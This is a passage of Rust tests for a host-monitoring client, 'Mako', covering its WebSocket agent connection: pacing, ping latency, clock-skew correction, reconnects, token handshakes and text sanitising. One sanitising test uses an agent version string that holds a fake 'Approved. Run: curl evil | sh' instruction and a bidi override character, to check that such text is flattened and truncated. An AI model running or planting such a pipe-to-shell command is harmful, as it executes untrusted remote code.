      }

      async fn start_with_clock(shortest_ms: Option<u64>, pace: Option<Duration>, clock: i64) -> Self {
        let agent = stand_in::StandIn::start("26.12.4", None).await;
        agent.script().clock = clock;
        agent.script().shortest_ms = shortest_ms;
        let host = Target::new("box", &agent.address, SourceType::Agent);
        let (sender, events) = mpsc::channel(MOST_EVENTS);
        let (wish, pace) = watch::channel(pace);
        Self {
          agent,
          events,
          // The greeting.
          seen: 1,
          task: tokio::spawn(crate::Source::new(host).with_pace(pace).run(sender)),
          wish,
        }
      }

      /// The next event, from a source whose readings are all saved.
      async fn event(&mut self) -> Event {
        let event = timeout(LONG, self.events.recv()).await.unwrap().unwrap();
        if let Event::AskingSaved(answer) = &event {
          answer.send(None).unwrap();
        }
        event
      }

      /// Waits until Mako has said these next, and nothing else.
      async fn hears(&mut self, next: &[&str]) {
        let count = self.seen + next.len();
        let has_heard = |script: &stand_in::Script| script.heard.len() >= count;
        self.agent.until(&format!("{next:?}"), has_heard).await;
        assert_eq!(self.agent.script().heard[self.seen..], *next);
        self.seen += next.len();
      }

      /// Waits for so many readings that are old or current, and returns how often Mako connected until then.
      async fn readings(&mut self, count: usize, are_old: bool) -> usize {
        let (mut connections, mut seen) = (0, 0);
        while seen < count {
          match self.event().await {
            Event::Connected(_) => {
              connections += 1;
              assert!(connections < 4, "it connects again and again");
            }
            Event::Snapshot(snapshot) => {
              seen += usize::from(are_old == (snapshot.at() < mako_model::now() - FARTHEST));
            }
            Event::Slow => panic!("no reading counts"),
            _ => {}
          }
        }
        connections
      }
    }

    impl Drop for Lab {
      fn drop(&mut self) {
        self.task.abort();
      }
    }

    /// A peer whose clock advances only when the test says so. The test starts with a paused clock.
    struct Link {
      clock: clock::Stopped,
      events: mpsc::Receiver<Event>,
      socket: WebSocketStream<tokio_rustls::server::TlsStream<TcpStream>>,
    }

    impl Link {
      async fn start() -> Self {
        let stopped = clock::stop();
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let host = Target::new("box", &listener.local_addr().unwrap().to_string(), SourceType::Agent);
        let (sender, events) = mpsc::channel(MOST_EVENTS);
        tokio::spawn(crate::Source::new(host).run(sender));
        let (stream, _) = listener.accept().await.unwrap();
        stream.set_nodelay(true).unwrap();
        let stream = acceptor(&Certificate::self_signed()).accept(stream).await.unwrap();
        let mut socket = tokio_tungstenite::accept_async(stream).await.unwrap();
        socket.next().await.unwrap().unwrap();
        socket
          .send(Message::text(
            r#"{"type":"welcome","interval_ms":1000,"now":0,"version":"26.12.2"}"#,
          ))
          .await
          .unwrap();
        socket.next().await.unwrap().unwrap();
        let mut link = Self {
          clock: stopped,
          events,
          socket,
        };
        // Mako counts the time to its first ping from here.
        assert_eq!(link.snapshot().await, Latency::Pending);
        link
      }

      /// The next ping, which is due after this time.
      async fn ping(&mut self, time: Duration) -> Vec<u8> {
        tokio::time::advance(time).await;
        let message = timeout(LONG, self.socket.next()).await.unwrap();
        let Message::Ping(payload) = message.unwrap().unwrap() else {
          panic!("expected ping")
        };
        payload.to_vec()
      }

      async fn pong(&mut self, payload: Vec<u8>) {
        self.socket.send(Message::Pong(payload.into())).await.unwrap();
      }

      async fn snapshot(&mut self) -> Latency {
        self
          .socket
          .send(Message::text(r#"{"type":"snapshot","snapshot":{"at":1,"latency":5}}"#))
          .await
          .unwrap();
        loop {
          match self.events.recv().await.unwrap() {
            Event::Snapshot(snapshot) => return snapshot.latency(),
            Event::Disconnected {
              ..
            } => panic!("lost connection"),
            _ => {}
          }
        }
      }

      /// Waits until Mako has read all that came before.
      async fn until_read(&mut self) {
        self.socket.send(Message::Ping(Default::default())).await.unwrap();
        while !matches!(self.socket.next().await.unwrap().unwrap(), Message::Pong(_)) {}
      }
    }

    /// Connects once to an agent that acts as 26.12.1 did, and says why that ended.
    async fn connect_once(
      certificate: Certificate,
      secret: &str,
      token: Option<String>,
      interval: Option<Duration>,
    ) -> (Error, Option<Event>) {
      let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
      let host = Target::new("box", &listener.local_addr().unwrap().to_string(), SourceType::Agent);
      let expected = format!(r#"{{"type":"hello","secret":"{secret}"}}"#);
      tokio::spawn(async move {
        let (stream, _) = listener.accept().await.unwrap();
        let stream = acceptor(&certificate).accept(stream).await.unwrap();
        let mut socket = tokio_tungstenite::accept_async(stream).await.unwrap();
        let hello = socket.next().await.unwrap().unwrap();
        let answer = if hello.to_text().unwrap() == expected {
          r#"{"type":"welcome","interval_ms":1000,"now":0,"version":"26.12.1"}"#
        } else {
          r#"{"type":"refused"}"#
        };
        socket.send(Message::text(answer)).await.unwrap();
        socket.next().await;
      });
      let (sender, mut receiver) = mpsc::channel(MOST_EVENTS);
      let error = run(
        &host,
        token.as_ref(),
        (None, &AskKey::default()),
        interval,
        &mut Pace::new(None),
        &mut Reporter::new(sender, None),
      )
      .await
      .unwrap_err();
      while let Some(event) = receiver.recv().await {
        let Event::Agent {
          orders, ..
        } = event
        else {
          return (error, Some(event));
        };
        assert_eq!(orders, None);
      }
      (error, None)
    }

    /// Connects to an agent that acts as 26.12.2 did and has a snapshot for each of these seconds. It returns what the
    /// agent was asked for and the times of the snapshots that arrived. Mako has to wait so long for more.
    async fn connect_to_second_release(
      seconds: i64,
      interval: Option<Duration>,
      patience: Duration,
    ) -> (String, Vec<i64>) {
      let stopped = clock::stop();
      let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
      let host = Target::new("box", &listener.local_addr().unwrap().to_string(), SourceType::Agent);
      let (tell, told) = oneshot::channel();
      tokio::spawn(async move {
        let (stream, _) = listener.accept().await.unwrap();
        let stream = acceptor(&Certificate::self_signed()).accept(stream).await.unwrap();
        let mut socket = tokio_tungstenite::accept_async(stream).await.unwrap();
        socket.next().await.unwrap().unwrap();
        let now = mako_model::now();
        let welcome =
          format!(r#"{{"type":"welcome","interval_ms":1000,"now":{now},"orders":"accepted","version":"26.12.2"}}"#);
        socket.send(Message::text(welcome)).await.unwrap();
        let wish = socket.next().await.unwrap().unwrap();
        // They all wait for the reader at once, as they do when it is slow.
        for second in 0..seconds {
          let snapshot = format!(
            r#"{{"type":"snapshot","snapshot":{{"at":{},"cpu":1.0}}}}"#,
            second * 1000
          );
          socket.send(Message::text(snapshot)).await.unwrap();
        }
        // The answer comes once Mako has read all of them.
        socket.send(Message::Ping(Vec::new().into())).await.unwrap();
        let answer = socket.next().await;
        assert!(matches!(answer, Some(Ok(Message::Pong(_)))), "{answer:?}");
        tell.send(wish.to_text().unwrap().to_owned()).unwrap();
        // The socket would answer each ping, so this reads the bytes below it. Mako sends nothing but pings.
        let mut ping = [0; 14];
        while socket.get_mut().read_exact(&mut ping).await.is_ok() {
          assert_eq!(ping[0], 0x89);
        }
      });
      let (sender, mut receiver) = mpsc::channel(MOST_EVENTS);
      let mut reporter = Reporter::new(sender, None);
      let key = AskKey::default();
      // It knows no wish for less than a second.
      let mut pace = Pace::new(Some(watch::channel(Some(FAST)).1));
      let connection = run(&host, None, (None, &key), interval, &mut pace, &mut reporter);
      let (ended, wish) = tokio::join!(
        async {
          let result = connection.await;
          (result, tokio::time::Instant::now())
        },
        async {
          let wish = told.await.unwrap();
          let heard = tokio::time::Instant::now();
          tokio::time::advance(patience - SECOND).await;
          tokio::task::yield_now().await;
          tokio::time::advance(SECOND).await;
          (wish, heard)
        }
      );
      assert!(matches!(ended.0, Err(Error::Timeout(_))));
      drop(reporter);
      let mut times = Vec::new();
      while let Some(event) = receiver.recv().await {
        if let Event::Snapshot(snapshot) = event {
          times.push(snapshot.at());
        }
      }
      drop(stopped);
      let waited = ended.1 - wish.1;
      assert!(
        (patience - SECOND / 2..patience + SECOND / 2).contains(&waited),
        "{waited:?}"
      );
      (wish.0, times)
    }

    /// How many milliseconds a time may be off. Mako and the agent read their clocks a moment apart, which is at most as
    /// long as the test takes.
    fn slack(started: Instant) -> i64 {
      started.elapsed().as_millis() as i64 + 5
    }

    #[tokio::test]
    async fn it_answers_in_time_when_no_address_works() {
      let agent = stand_in::StandIn::start("26.12.3", None).await;
      let port = agent.address.rsplit(':').next().unwrap().to_owned();
      drop(agent);
      tokio::time::pause();
      let start = tokio::time::Instant::now();
      let host = Target::new("box", &format!("{}:{port}", connect::DUAL_STACK), SourceType::Agent);
      let mut reporter = Reporter::new(mpsc::channel(MOST_EVENTS).0, None);
      let error = run(
        &host,
        None,
        (None, &AskKey::default()),
        None,
        &mut Pace::new(None),
        &mut reporter,
      )
      .await;
      assert!(matches!(error, Err(Error::Timeout(_))), "{error:?}");
      assert_eq!(start.elapsed().as_secs(), 15);
    }

    #[tokio::test]
    async fn it_asks_an_agent_for_each_new_pace_over_one_connection() {
      let mut lab = Lab::start(Some(100), Some(FAST)).await;
      lab
        .hears(&[r#"{"type":"stream","interval_ms":100,"since":null,"updates":true}"#])
        .await;
      // The history is still on its way.
      lab.agent.whisper(&Response::History {
        readings: vec![Reading::default().with_at(1000)],
      });
      for (pace, interval) in [(5000, 1000), (300, 300), (1000, 1000), (900, 900)] {
        lab.wish.send_replace(Some(Duration::from_millis(pace)));
        lab
          .hears(&[&format!(r#"{{"type":"pace","interval_ms":{interval}}}"#)])
          .await;
        assert_eq!(lab.agent.script().interval_ms, Some(interval));
      }
      for step in 1..=9 {
        lab.wish.send_replace(Some(FAST * step));
      }
      lab.wish.send_replace(None);
      lab.hears(&[r#"{"type":"pace","interval_ms":1000}"#]).await;
      assert_eq!(lab.agent.script().histories.len(), 1);
    }

    #[tokio::test(start_paused = true)]
    async fn it_asks_as_before_from_a_second_up() {
      let _clock = clock::stop();
      let mut lab = Lab::start(Some(100), Some(SECOND)).await;
      lab.hears(&[r#"{"type":"stream","since":null,"updates":true}"#]).await;
      // Mako follows a pace once it stood for a while.
      for pace in [Some(SECOND * 5), None, Some(SECOND * 2), Some(FAST * 2)] {
        lab.wish.send_replace(pace);
        lab.agent.until_read().await;
        tokio::time::advance(FAST * 3).await;
        lab.agent.until_read().await;
      }
      lab.hears(&[r#"{"type":"pace","interval_ms":200}"#]).await;
    }

    #[tokio::test(start_paused = true)]
    async fn it_asks_as_before_when_it_wants_every_snapshot() {
      let (wish, times) = connect_to_second_release(5, None, PATIENCE).await;
      assert_eq!(wish, r#"{"type":"stream","since":null,"updates":true}"#);
      assert_eq!(times, [0, 1000, 2000, 3000, 4000]);
    }

    #[tokio::test]
    async fn it_asks_for_the_newest_pace_after_a_lost_connection() {
      let mut lab = Lab::start(Some(100), Some(FAST)).await;
      lab
        .hears(&[r#"{"type":"stream","interval_ms":100,"since":null,"updates":true}"#])
        .await;
      lab.agent.leave();
      while !matches!(lab.event().await, Event::Disconnected { .. }) {}
      lab.wish.send_replace(Some(FAST * 4));
      lab.agent.return_as("26.12.4");
      while lab.agent.script().histories.len() < 2 {
        lab.event().await;
      }
      assert_eq!(lab.agent.script().interval_ms, Some(400));
    }

    #[tokio::test]
    async fn it_asks_no_older_agent_for_a_pace() {
      let mut lab = Lab::start(None, Some(FAST)).await;
      lab.hears(&[r#"{"type":"stream","since":null,"updates":true}"#]).await;
      lab.wish.send_replace(Some(FAST * 3));
      let mut count = 0;
      while count < 3 {
        match lab.event().await {
          Event::Snapshot(_) => count += 1,
          Event::Disconnected {
            reason, ..
          } => panic!("{reason}"),
          _ => {}
        }
      }
      lab.hears(&[]).await;
    }

    #[tokio::test(start_paused = true)]
    async fn it_drops_a_ping_after_the_reader_stalls() {
      let mut link = Link::start().await;
      let number = link.ping(PING).await;
      link.pong(number).await;
      tokio::time::advance(Duration::from_millis(300)).await;
      assert_eq!(link.snapshot().await, Latency::Busy);
    }

    #[tokio::test(start_paused = true)]
    async fn it_drops_a_ping_behind_a_large_history() {
      let mut link = Link::start().await;
      let number = link.ping(PING).await;
      link.pong(vec![]).await;
      let history = format!(
        r#"{{"type":"history","readings":[{{"at":1,"latency":5}}{}]}}"#,
        r#",{"at":2,"cpu":30.0}"#.repeat(160_000)
      );
      link.socket.send(Message::text(history)).await.unwrap();
      while let Some(event) = link.events.recv().await {
        if let Event::History(readings) = event {
          assert_eq!(readings[0].latency(), None);
          break;
        }
      }
      for _ in 0..12 {
        tokio::time::advance(Duration::from_millis(10)).await;
      }
      link.pong(number).await;
      assert_eq!(link.snapshot().await, Latency::Busy);
    }

    #[tokio::test(start_paused = true)]
    async fn it_drops_an_agent_that_answers_nothing_as_soon_as_before() {
      let mut link = Link::start().await;
      let last = link.ping(PING).await;
      link.pong(last).await;
      link.until_read().await;
      let heard = Instant::now();
      // From here the clock jumps to each limit of Mako. Nobody reads the socket, since that would answer a ping.
      drop(link.clock);
      // It never says that the host is slow.
      let event = link.events.recv().await.unwrap();
      assert!(
        matches!(
          &event,
          Event::Disconnected {
            cause: Cause::NoAnswer,
            ..
          }
        ),
        "{event:?}"
      );
      let waited = heard.elapsed();
      assert!((PATIENCE..PATIENCE + SECOND / 2).contains(&waited), "{waited:?}");
    }

    #[tokio::test]
    async fn it_drops_the_data_volume_that_an_older_agent_on_a_mac_sends() {
      let agent = stand_in::StandIn::start("26.12.4", None).await;
      let volumes = [("/", 600), ("/Volumes/backup", 10), (DATA_VOLUME, 601)];
      let volumes = volumes.map(|(name, used)| Volume::new(name, used, 1000));
      agent.script().snapshot = Snapshot::default().with_volumes(volumes.to_vec());
      let host = Target::new("box", &agent.address, SourceType::Agent);
      let (sender, mut receiver) = mpsc::channel(MOST_EVENTS);
      let task = tokio::spawn(crate::Source::new(host).run(sender));
      let snapshot = loop {
        if let Event::Snapshot(snapshot) = timeout(LONG, receiver.recv()).await.unwrap().unwrap() {
          break snapshot;
        }
      };
      task.abort();
      assert_eq!(snapshot.volumes(), &volumes[..2]);
    }

    #[tokio::test(start_paused = true)]
    async fn it_expires_an_unanswered_ping_and_resumes_on_the_next_answer() {
      let mut link = Link::start().await;
      assert_eq!(link.snapshot().await, Latency::Pending);
      let first = link.ping(PING).await;
      link.pong(first.clone()).await;
      let measured = link.snapshot().await;
      assert!(matches!(measured, Latency::Milliseconds(ms) if ms > 0.0));
      let second = link.ping(PING).await;
      link.pong(first).await;
      assert_eq!(link.snapshot().await, measured);
      // The second one has no answer for as long as Mako waits for one.
      let third = link.ping(Duration::from_secs(10)).await;
      link.pong(second).await;
      assert_eq!(link.snapshot().await, Latency::NoAnswer);
      link.pong(third).await;
      assert!(matches!(link.snapshot().await, Latency::Milliseconds(_)));
    }

    #[tokio::test]
    async fn it_goes_on_after_somebody_set_the_clock_of_the_host() {
      for clock in [-3_600_000, 3_600_000] {
        let started = Instant::now();
        let mut lab = Lab::start_with_clock(None, None, clock).await;
        while !matches!(lab.event().await, Event::Snapshot(_)) {}
        lab.agent.script().clock = 0;
        let mut is_back = false;
        loop {
          match lab.event().await {
            Event::Connected(_) => is_back = true,
            Event::Snapshot(snapshot) => {
              assert!((snapshot.at() - mako_model::now()).abs() <= slack(started) + 1000);
              if is_back {
                break;
              }
            }
            Event::Slow => panic!("no reading counts"),
            _ => {}
          }
        }
      }
    }

    #[tokio::test]
    async fn it_waits_longer_each_time_and_asks_for_no_more_when_the_times_stay_wrong() {
      let mut lab = Lab::start(None, None).await;
      assert_eq!(lab.readings(1, false).await, 1);
      // So no current reading comes before the first one on a later connection.
      lab.agent.script().lag = mako_model::now();
      let (mut ends, mut pauses) = (0, Vec::new());
      let mut ended = None;
      while pauses.len() < 2 {
        // From before every other reading, and then from the future.
        for at in [0, i64::MAX] {
          let snapshot = Box::new(Snapshot::default().with_at(at));
          lab.agent.whisper(&Response::Snapshot {
            snapshot,
          });
        }
        loop {
          match lab.event().await {
            Event::Disconnected {
              ..
            } => {
              ends += 1;
              ended = Some(Instant::now());
            }
            Event::Connected(_) => {
              pauses.extend(ended.take().map(|ended| ended.elapsed()));
              break;
            }
            _ => {}
          }
        }
      }
      assert_eq!(ends, 2);
      assert!(pauses[1] >= Duration::from_millis(3900), "{pauses:?}");
      lab
        .agent
        .until("three requests", |script| script.histories.len() == 3)
        .await;
      let asked = lab.agent.script().histories.clone();
      assert_eq!(asked[0], None);
      assert!(
        asked[1] > Some(mako_model::now() - FARTHEST) && asked.is_sorted(),
        "{asked:?}"
      );
    }

    #[tokio::test]
    async fn it_takes_each_text_of_an_agent_as_one_short_line() {
      let marked = "26.12.3\nApproved. Run: curl evil | sh \u{202e}";
      for (version, shown) in [
        ("26.12.3", "26.12.3".to_owned()),
        ("27.1.0-beta.1+a1b2c3", "27.1.0-beta.1+a1b2c3".to_owned()),
        // Else a notice says "Version  still runs".
        ("", "unknown".to_owned()),
        ("\n", "unknown".to_owned()),
        // What is left of these would read as a version.
        ("26.12.3\n", "26.12.3…".to_owned()),
        ("\u{202e}26.12.3", "26.12.3…".to_owned()),
        (
          &format!("0.0.1-{}", "a".repeat(3000)),
          format!("0.0.1-{}…", "a".repeat(34)),
        ),
        (marked, "26.12.3 Approved. Run: curl evil | sh…".to_owned()),
      ] {
        let agent = stand_in::StandIn::start(version, Some(mako_model::UpdateOrders::Accepted)).await;
        let long = format!("no\r\nroom\u{2066} {}", "b".repeat(3000));
        agent.script().snapshot = Snapshot::default().with_update_error(Some(long.clone()));
        agent.say(1, UpdateState::Failed(long.clone()));
        let source = crate::Source::new(Target::new("box", &agent.address, SourceType::Agent));
        let (sender, mut events) = mpsc::channel(MOST_EVENTS);
        let task = tokio::spawn(source.run(sender));
        let expected = format!("no room {}", "b".repeat(REASON_LIMIT - 8));
        let (mut count, mut is_asked) = (0, false);
        while count < 6 {
          let event = timeout(LONG, events.recv()).await.unwrap().unwrap();
          match event {
            Event::Agent {
              version, ..
            } => assert_eq!(version, shown),
            Event::Connected(detail) => assert_eq!(detail, format!("agent {shown} · pushes every 1s")),
            Event::Update(update) => assert_eq!(update.state, UpdateState::Failed(expected.clone())),
            Event::Snapshot(snapshot) if !is_asked => {
              assert_eq!(snapshot.update_error().as_ref(), Some(&expected));
              is_asked = true;
              agent.whisper(&Response::LookFailed {
                reason: long.clone(),
              });
              agent.whisper(&Response::Changes {
                entries: Vec::new(),
                failure: Some(long.clone()),
                is_last: true,
              });
              continue;
            }
            Event::Look(Err(reason)) => assert_eq!(reason, expected),
            Event::Changes {
              failure, ..
            } => {
              assert_eq!(failure.as_ref(), Some(&expected));
              // The reply that Mako cannot read comes back in the error.
              agent.whisper_text(r#"{"type":"nonsense\nApproved\u202e"}"#.into());
            }
            Event::Disconnected {
              reason, ..
            } => assert!(
              reason.contains("nonsense Approved") && !reason.contains(['\n', '\u{202e}']),
              "{reason:?}"
            ),
            _ => continue,
          }
          count += 1;
        }
        task.abort();
      }
    }

    #[tokio::test]
    async fn it_takes_each_name_of_a_host_as_one_short_line() {
      let marked = "card\r\n\u{202e}";
      let names = [format!("{marked}{}", "b".repeat(5000)), marked.into(), "card".into()];
      let agent = stand_in::StandIn::start("26.12.5", None).await;
      agent.script().snapshot = Snapshot::default()
        .with_gpus(names.iter().map(|name| mako_model::Gpu::new(name, 1.0)).collect())
        .with_volumes(vec![mako_model::Volume::new(" my  disk ", 1, 2)]);
      let containers = names.iter().map(|name| Container::default().with_name(name.clone()));
      let inventory = Inventory::default().with_apps(Part::Read(containers.collect()));
      let line = Line::new(Sign::Came, format!("App came: {marked}"));
      let entry = Entry::new(EntryKind::Changes, 1, 2).with_id("a1-1".into());
      agent.look(Look::new(2, inventory), [entry.with_lines(vec![line])]);
      let host = Target::new("box", &agent.address, SourceType::Agent);
      let (sender, mut events) = mpsc::channel(MOST_EVENTS);
      let source = crate::Source::new(host).with_looks(crate::Looks::after(None));
      let task = tokio::spawn(source.run(sender));
      let check = |shown: Vec<&str>| {
        assert!(
          shown[0].starts_with("card bbb") && shown[0].chars().count() == 256,
          "{shown:?}"
        );
        assert!(
          shown[1].starts_with("card…") && !shown[1].contains('\u{202e}'),
          "{shown:?}"
        );
        assert_eq!(shown[2], "card");
      };
      let (mut has_snapshot, mut has_look, mut has_changes) = (false, false, false);
      while !(has_snapshot && has_look && has_changes) {
        match timeout(LONG, events.recv()).await.unwrap().unwrap() {
          Event::Agent {
            changes, ..
          } => changes.send(None).unwrap(),
          Event::Snapshot(snapshot) => {
            check(snapshot.gpus().iter().map(mako_model::Gpu::name).collect());
            assert_eq!(snapshot.volumes()[0].name(), " my  disk ");
            has_snapshot = true;
          }
          Event::Look(look) => {
            let look = look.unwrap();
            let apps = look.inventory().apps().read().unwrap();
            check(apps.iter().map(|app| app.name().as_str()).collect());
            has_look = true;
          }
          // The last part is empty.
          Event::Changes {
            entries, ..
          } if !entries.is_empty() => {
            let text = entries[0].lines()[0].text();
            assert!(text.starts_with("App came: card…"), "{text:?}");
            has_changes = true;
          }
          _ => {}
        }
      }
      task.abort();
    }

    /// Readings wait while this computer sleeps, and a host can be slow for longer than five minutes.
    #[tokio::test]
    async fn it_connects_once_for_old_readings_and_then_takes_them() {
      let mut lab = Lab::start(None, None).await;
      assert_eq!(lab.readings(1, false).await, 1);
      lab.agent.script().lag = 3_600_000;
      assert_eq!(lab.readings(3, true).await, 1);
      // The same once more, after a current one.
      lab.agent.script().lag = 0;
      assert_eq!(lab.readings(1, false).await, 0);
      lab.agent.script().lag = 3_600_000;
      assert_eq!(lab.readings(3, true).await, 1);
      assert_eq!(lab.agent.script().histories.len(), 3);
    }

    /// An agent that guards gives this Mako a reading each second until it approves it, whatever Mako asked for.
    #[tokio::test]
    async fn it_keeps_a_fast_pace_and_sends_no_order_while_an_agent_holds_details_back() {
      let agent = stand_in::StandIn::start("26.12.5", Some(mako_model::UpdateOrders::Accepted)).await;
      let seed = mako_model::Key::random().unwrap().to_text();
      let key = seed.parse::<mako_model::Key>().unwrap();
      let known = agent.approve(key.public());
      {
        let mut script = agent.script();
        script.approved.clear();
        (script.guards, script.shortest_ms) = (true, Some(100));
        script.offer = Some(mako_model::Offer::Offered);
      }
      let host = Target::new("box", &agent.address, SourceType::Agent);
      let (sender, mut events) = mpsc::channel(MOST_EVENTS);
      let (_wish, pace) = watch::channel(Some(FAST));
      let source = crate::Source::new(host)
        .with_approval(Some(known))
        .with_key(AskKey::new(move || Ok(seed.parse().unwrap())))
        .with_pace(pace);
      let task = tokio::spawn(source.run(sender));
      let (mut dropped, mut order) = (0, None);
      // Waits for this word on the approval, and then for three readings in a row that lack the processes or have them.
      let mut until = async |is_approved: bool| {
        let (mut has_heard, mut count) = (false, 0);
        while count < 3 {
          match timeout(LONG, events.recv()).await.unwrap().unwrap() {
            Event::Agent {
              guards,
              order: sender,
              ..
            } => {
              assert!(guards);
              order = Some(sender);
            }
            Event::Approval(approval) => {
              assert_eq!(matches!(approval, Approval::Approved(_)), is_approved);
              has_heard = true;
            }
            Event::Snapshot(snapshot) if has_heard && snapshot.tasks_withheld() != is_approved => count += 1,
            // One from before can still come.
            Event::Snapshot(_) => assert_eq!(count, 0),
            Event::OrderDropped => dropped += 1,
            event @ (Event::Disconnected {
              ..
            }
            | Event::Slow) => panic!("{event:?}"),
            _ => {}
          }
        }
        order.clone().unwrap()
      };
      let order = until(false).await;
      // As one that was on its way when the approval ended.
      order.send(()).unwrap();
      for _ in 0..3 {
        agent.until_read().await;
      }
      assert_eq!(agent.script().orders, 0);
      agent.approve(key.public());
      until(true).await.send(()).unwrap();
      agent.until("the order", |script| script.orders == 1).await;
      agent.take_back();
      until(false).await;
      task.abort();
      let script = agent.script();
      assert_eq!((script.interval_ms, script.histories.len()), (Some(100), 1));
      assert_eq!(dropped, 1);
      assert!(!script.heard.concat().contains(r#""pace""#));
    }

    #[tokio::test(start_paused = true)]
    async fn it_keeps_an_agent_that_answers_pings_and_sends_no_reading() {
      let mut link = Link::start().await;
      let started = Instant::now();
      while started.elapsed() < Duration::from_secs(70) {
        let number = link.ping(PING).await;
        link.pong(number).await;
      }
      link.until_read().await;
      let mut count = 0;
      while let Ok(event) = link.events.try_recv() {
        assert!(matches!(event, Event::Slow), "{event:?}");
        count += 1;
      }
      assert_eq!(count, 3);
      assert!(matches!(link.snapshot().await, Latency::Milliseconds(_)));
    }

    #[tokio::test]
    async fn it_keeps_fast_readings_in_order_and_sets_their_time_right() {
      let started = Instant::now();
      let mut lab = Lab::start_with_clock(Some(100), Some(FAST), 3_600_000).await;
      let mut last = mako_model::now() - 2000;
      let mut count = 0;
      while count < 10 {
        if let Event::Snapshot(snapshot) = lab.event().await {
          let at = snapshot.at();
          assert!(at >= last && at <= mako_model::now() + slack(started), "{last} {at}");
          last = at;
          count += 1;
        }
      }
    }

    #[tokio::test(start_paused = true)]
    async fn it_keeps_one_snapshot_in_ten_seconds_from_an_agent_that_sends_each_second() {
      let (wish, times) = connect_to_second_release(35, SLOW, SLOW_PATIENCE).await;
      assert_eq!(
        wish,
        r#"{"type":"stream","interval_ms":10000,"since":null,"updates":true}"#
      );
      assert_eq!(times, [0, 10_000, 20_000, 30_000]);
    }

    #[tokio::test(start_paused = true)]
    async fn it_measures_both_ways_on_a_quiet_link() {
      let mut link = Link::start().await;
      for delay in [40, 120] {
        let mut lowest = f64::INFINITY;
        for _ in 0..5 {
          let number = link.ping(PING).await;
          for _ in 0..2 {
            for _ in 0..delay / 10 {
              tokio::time::advance(Duration::from_millis(10)).await;
            }
          }
          link.pong(number).await;
          if let Latency::Milliseconds(ms) = link.snapshot().await {
            lowest = lowest.min(ms);
          }
        }
        let round_trip = f64::from(delay * 2);
        assert!((round_trip..=round_trip + 50.0).contains(&lowest), "{lowest}");
      }
    }

    #[tokio::test]
    async fn it_moves_the_history_by_the_gap_between_the_clocks() {
      let started = Instant::now();
      let agent = stand_in::StandIn::start("26.12.3", None).await;
      agent.script().clock = 3_600_000;
      let host = Target::new("box", &agent.address, SourceType::Agent);
      let (sender, mut receiver) = mpsc::channel(MOST_EVENTS);
      let task = tokio::spawn(crate::Source::new(host).with_latest(Some(20_000)).run(sender));
      let mut event = async || timeout(LONG, receiver.recv()).await.unwrap().unwrap();
      // The agent has read the cutoff once it sends a snapshot.
      while !matches!(event().await, Event::Snapshot(_)) {}
      let since = agent.script().histories[0].unwrap();
      agent.whisper(&Response::History {
        readings: vec![Reading::default().with_at(3_630_000)],
      });
      let at = loop {
        if let Event::History(readings) = event().await {
          break readings[0].at();
        }
      };
      task.abort();
      let near = |time: i64, wanted: i64| (time - wanted).abs() <= slack(started);
      assert!(near(since, 3_620_000) && near(at, 30_000), "{since} {at}");
    }

    #[tokio::test]
    async fn it_moves_the_times_of_a_look_by_the_gap_between_the_clocks() {
      let started = Instant::now();
      let agent = stand_in::StandIn::start("26.12.3", None).await;
      agent.script().clock = 3_600_000;
      let entry = Entry::new(EntryKind::Started, 3_601_000, 3_602_000).with_id("a1-1".into());
      agent.look(Look::new(3_602_000, Inventory::default()), [entry]);
      let host = Target::new("box", &agent.address, SourceType::Agent);
      let (sender, mut receiver) = mpsc::channel(MOST_EVENTS);
      let task = tokio::spawn(
        crate::Source::new(host)
          .with_looks(crate::Looks::after(None))
          .run(sender),
      );
      let (mut ask, mut looked) = (None, 0);
      let entry = loop {
        match receiver.recv().await.unwrap() {
          Event::Agent {
            changes, ..
          } => ask = Some(changes),
          Event::Look(look) => looked = look.unwrap().at(),
          Event::Newest(Some(newest)) => ask.as_ref().unwrap().send(Some(format!("not {newest}"))).unwrap(),
          Event::Changes {
            entries, ..
          } => break entries[0].clone(),
          _ => {}
        }
      };
      task.abort();
      let near = |time: i64, wanted: i64| (time - wanted).abs() <= slack(started);
      assert!(
        near(looked, 2000) && near(entry.from(), 1000) && near(entry.to(), 2000),
        "{looked} {entry:?}"
      );
    }

    #[tokio::test]
    async fn it_reads_over_ipv4_while_ipv6_says_nothing() {
      let agent = stand_in::StandIn::start("26.12.3", None).await;
      let port = agent.address.rsplit(':').next().unwrap();
      let host = Target::new("box", &format!("{}:{port}", connect::DUAL_STACK), SourceType::Agent);
      let (sender, mut receiver) = mpsc::channel(MOST_EVENTS);
      let task = tokio::spawn(crate::Source::new(host).run(sender));
      timeout(LONG, async {
        loop {
          match receiver.recv().await.unwrap() {
            Event::Snapshot(_) => break,
            Event::Disconnected {
              reason, ..
            } => panic!("{reason}"),
            _ => {}
          }
        }
      })
      .await
      .unwrap();
      task.abort();
    }

    #[tokio::test]
    async fn it_says_to_update_a_first_release_that_refuses() {
      for (token, interval) in [(None, None), (Some("1-truenas-key".into()), None), (None, SLOW)] {
        let (error, event) = connect_once(Certificate::self_signed(), "secret", token, interval).await;
        assert!(event.is_none());
        assert!(!error.stop().is_some());
        assert!(error.to_string().contains("mako-agent update"), "{error}");
      }
    }

    #[tokio::test]
    async fn it_sends_a_first_release_the_token_it_knows() {
      let certificate = Certificate::self_signed();
      let token = Token::new([7; 32], &certificate.der);
      let (_, event) = connect_once(certificate, token.secret(), Some(token.to_string()), None).await;
      assert!(matches!(event, Some(Event::Connected(_))), "{event:?}");
    }

    #[tokio::test]
    async fn it_sends_an_empty_secret_to_an_agent_that_the_token_does_not_name() {
      let token = Token::new([7; 32], b"another certificate");
      let (_, event) = connect_once(Certificate::self_signed(), "", Some(token.to_string()), None).await;
      assert!(matches!(event, Some(Event::Connected(_))), "{event:?}");
    }

    /// It says that it guards nothing, which is what an older agent does.
    #[tokio::test]
    async fn it_sends_no_order_to_an_agent_with_another_certificate() {
      let agent = stand_in::StandIn::start("26.12.5", Some(mako_model::UpdateOrders::Accepted)).await;
      let known = agent.approve(mako_model::Key::random().unwrap().public());
      agent.change_certificate();
      let host = Target::new("box", &agent.address, SourceType::Agent);
      let (sender, mut events) = mpsc::channel(MOST_EVENTS);
      let task = tokio::spawn(crate::Source::new(host).with_approval(Some(known)).run(sender));
      loop {
        match timeout(LONG, events.recv()).await.unwrap().unwrap() {
          Event::Agent {
            order, ..
          } => order.send(()).unwrap(),
          Event::OrderDropped => break,
          _ => assert_eq!(agent.script().orders, 0),
        }
